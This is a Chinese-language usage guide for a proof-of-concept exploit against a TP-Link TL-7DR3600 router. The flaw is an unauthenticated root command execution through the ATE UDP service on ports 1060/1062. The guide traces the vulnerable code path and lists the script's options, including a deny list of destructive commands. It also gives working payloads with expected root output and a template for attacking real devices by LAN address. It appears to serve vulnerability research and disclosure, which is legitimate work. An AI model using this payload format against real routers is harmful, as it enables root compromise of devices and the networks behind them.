# F-08 PoC 使用说明

**漏洞**：TP-Link TL-7DR3600（固件 1.0.6 Build 20260701 Rel.37532）`/bin/dms` 中 ATE UDP 服务（UDP 1060/1062）未鉴权命令执行。

**文件**：`poc_F08.py`（单文件，仅依赖 Python 3 标准库）。

## 原理（简述）

```
apps_ateInit@0x004adb98  bind 0.0.0.0:1060 / 0.0.0.0:1062（来自 /conf/radioExtra.cap）
  → FUN_00476510@0x00476510  recvfrom
  → MmtAteParse@0x004ada20  按 \n 拆分成多行 ATE 命令
  → FUN_004ad2fc@0x004ad2fc strstr("echo ") && strstr("read") → systemExec(param_1)
                              strstr("cat ") → popen(param_1, "r")
                              其它 → systemExec(param_1)（兜底同样执行）
```

无登录、无 Token、无来源校验；dms 以 root 运行。

## 参数

| 参数 | 说明 |
| --- | --- |
| `--target HOST:PORT` | 目标地址与 UDP 端口，默认 `192.168.1.1:1060`；有效端口 1060 / 1062 |
| `--payload LINE` | ATE 命令文本；默认 `echo read; touch /tmp/ate_poc_marker`；发送前自动补 `\n` |
| `--marker-file PATH` | 可选：轮询目标侧（仿真环境为宿主可见路径）标记文件；出现即判定 PASS |
| `--wait SEC` | 轮询 `--marker-file` 的最长时间，默认 30 秒 |
| `--timeout SEC` | UDP `recvfrom` 超时，默认 2 秒 |
| `--safe` / `--unsafe` | 默认安全模式，拒绝含 `rm/reboot/poweroff/halt/mtd/flash/nvram/factory/restore/reset/kill/shutdown` 的载荷；`--unsafe` 关闭检查 |

## 仿真环境复现示例（已验证）

```bash
# 前提：dms 已以 qemu-arm-static 启动，rootfs 位于 /home/kali/fw/rootfs
# 启动/重启（脚本在 05_复现环境与脚本/，部署到 /home/kali/fw/ 后使用）
bash /home/kali/fw/restart_clean.sh
sleep 25   # 仿真环境下 ATE 工作线程约 20 秒后才处理命令

python3 poc_F08.py --target 127.0.0.1:1060 \
  --payload 'echo read; /bin/busybox id > /tmp/f08_uid_1060' \
  --marker-file /home/kali/fw/rootfs/tmp/f08_uid_1060 --wait 30

cat /home/kali/fw/rootfs/tmp/f08_uid_1060
# 期望：uid=0(root) gid=0(root) groups=0(root)
```

期望输出片段：

```
[>>>] UDP 127.0.0.1:1060 raw=b'echo read; /bin/busybox id > /tmp/f08_uid_1060\n' len=47
[<<<] peer=('127.0.0.1', 1060) resp_len=0 resp=b''
VERDICT: PASS (command_exec: marker /home/kali/fw/rootfs/tmp/f08_uid_1060 created on target side)
```

- 将 `--target` 改为 `127.0.0.1:1062`（或 LAN 地址 `192.168.1.1:1060/1062`）同样 PASS。
- 未监听端口对照：`--target 127.0.0.1:1061` → `VERDICT: FAIL`。

## 真实设备复现

```bash
python3 poc_F08.py --target <设备LAN地址>:1060 \
  --payload 'echo read; <可在设备侧观察到结果的命令>'
```

说明：`--marker-file` 适用于可访问目标文件系统的仿真环境；真实设备上请用可观察的副作用（或串口/日志）确认执行结果。`poc_F08.py` 默认只发送并等待空回包，不使用 `--marker-file` 时会返回 `INCONCLUSIVE`。

## 退出码

| 退出码 | 含义 |
| --- | --- |
| 0 | 提供 `--marker-file` 时标记出现（PASS）；未提供时已发送（INCONCLUSIVE） |
| 1 | 提供 `--marker-file` 但超时未出现（FAIL） |
| 2 | 安全模式拒绝了破坏性载荷 |
| 3 | 未提供 `--marker-file` 且无回包 |

## 注意

- 仅在授权测试环境使用；默认 `--safe`。
- 仿真环境缺陷/限制：ATE 线程约 20 秒启动延迟；收到命令后设备会向来源发送一个空 UDP 回包，故 `resp_len=0` 且 `peer` 非空属正常。
- 本漏洞不需要对 dms 二进制做任何 patch；校验值见 `../文件清单与校验值.txt`。
